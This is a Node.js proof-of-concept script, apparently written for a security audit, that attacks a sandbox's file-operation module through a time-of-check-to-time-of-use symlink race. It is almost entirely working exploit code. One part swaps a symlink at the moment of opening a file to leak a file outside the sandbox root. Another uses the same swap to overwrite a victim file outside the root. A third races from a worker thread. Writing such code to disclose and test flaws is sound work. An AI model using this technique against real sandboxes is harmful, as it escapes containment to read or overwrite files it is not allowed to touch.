// ATTACK 2: TOCTOU in fs-ops.mjs — the containment re-check is by PATH, never
// bound to the opened file descriptor. Two demonstrations:
//   A) deterministic: swap the symlink at exactly the moment of openSync
//      (perfectly-timed attacker) -> prove the window exists;
//   B) best-effort black-box race loop (no patching).
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { readTarget, writeTarget } from "./sandbox/src/integration/autoclaw/fs-ops.mjs";

const report = {};

function setup() {
  fs.rmSync(path.join(os.tmpdir(), "aces-toctou-root"), { recursive: true, force: true });
  fs.rmSync(path.join(os.tmpdir(), "aces-toctou-out"), { recursive: true, force: true });
  const root = path.join(os.tmpdir(), "aces-toctou-root");
  const outsideDir = path.join(os.tmpdir(), "aces-toctou-out");
  fs.mkdirSync(root, { recursive: true });
  fs.mkdirSync(outsideDir, { recursive: true });
  fs.writeFileSync(path.join(root, "inside.txt"), "INSIDE");
  fs.writeFileSync(path.join(outsideDir, "outside.txt"), "OUTSIDE-SECRET");
  fs.writeFileSync(path.join(outsideDir, "victim.txt"), "ORIGINAL-VICTIM");
  return { root, outsideDir, inside: path.join(root, "inside.txt"), link: path.join(root, "link.txt") };
}

// ---- A) deterministic window proof (read direction) ----
{
  const { root, link, inside } = setup();
  fs.symlinkSync(inside, link, "file");
  const orig = fs.openSync;
  let flipped = 0;
  fs.openSync = function (p, flags, ...rest) {
    if (p === link) {
      // attacker wins the race with perfect timing:
      fs.unlinkSync(link);
      fs.symlinkSync(path.join(os.tmpdir(), "aces-toctou-out", "outside.txt"), link, "file");
      const fd = orig.call(fs, p, flags, ...rest);
      fs.unlinkSync(link);
      fs.symlinkSync(inside, link, "file");
      flipped++;
      return fd;
    }
    return orig.call(fs, p, flags, ...rest);
  };
  try {
    const res = readTarget(root, "link.txt");
    // st.size of the INSIDE file caps the read, so the leak is truncated to 6 bytes.
    report.deterministic_read = {
      flipped,
      leaked_outside_content: res.content === "OUTSID",
      content: String(res.content),
    };
  } catch (e) {
    report.deterministic_read = { error: e.code ?? e.message };
  } finally {
    fs.openSync = orig;
  }
}

// ---- A2) deterministic window proof (write direction: arbitrary overwrite) ----
{
  const { root, link, inside } = setup();
  fs.symlinkSync(inside, link, "file");
  const orig = fs.openSync;
  const victim = path.join(os.tmpdir(), "aces-toctou-out", "victim.txt");
  fs.openSync = function (p, flags, ...rest) {
    if (p === link) {
      fs.unlinkSync(link);
      fs.symlinkSync(victim, link, "file");
      const fd = orig.call(fs, p, flags, ...rest);
      fs.unlinkSync(link);
      fs.symlinkSync(inside, link, "file");
      return fd;
    }
    return orig.call(fs, p, flags, ...rest);
  };
  try {
    writeTarget(root, "link.txt", "PWNED-BY-TOCTOU");
    report.deterministic_write = {
      victim_content: fs.readFileSync(victim, "utf8"),
      escaped: fs.readFileSync(victim, "utf8") === "PWNED-BY-TOCTOU",
    };
  } catch (e) {
    report.deterministic_write = { error: e.code ?? e.message };
  } finally {
    fs.openSync = orig;
  }
}

// ---- B) black-box race loop (read direction, no patching) ----
{
  const { root, link, inside } = setup();
  const outside = path.join(os.tmpdir(), "aces-toctou-out", "outside.txt");
  fs.symlinkSync(inside, link, "file");
  const workerSrc = `
    const fs = require("node:fs");
    const link = ${JSON.stringify(link)};
    const inside = ${JSON.stringify(inside)};
    const outside = ${JSON.stringify(outside)};
    let toOutside = true;
    while (true) {
      try {
        fs.unlinkSync(link);
        fs.symlinkSync(toOutside ? outside : inside, link, "file");
        toOutside = !toOutside;
      } catch {}
    }
  `;
  const { Worker } = await import("node:worker_threads");
  const worker = new Worker(workerSrc, { eval: true });
  await new Promise((r) => setTimeout(r, 200));
  let wins = 0;
  let escapes = 0;
  let errors = 0;
  let reads = 0;
  const N = 1500;
  const t0 = Date.now();
  for (let i = 0; i < N && Date.now() - t0 < 60000; i++) {
    try {
      const res = readTarget(root, "link.txt");
      reads++;
      if (res.content === "OUTSIDE-SECRET") wins++;
    } catch (e) {
      if (e.code === "PATH-ESCAPE") escapes++;
      else errors++;
    }
  }
  await worker.terminate();
  report.blackbox_race = { attempts: N, reads, wins, path_escape_blocks: escapes, errors, note: "worker flips skipped" };
}
console.log(JSON.stringify(report, null, 2));
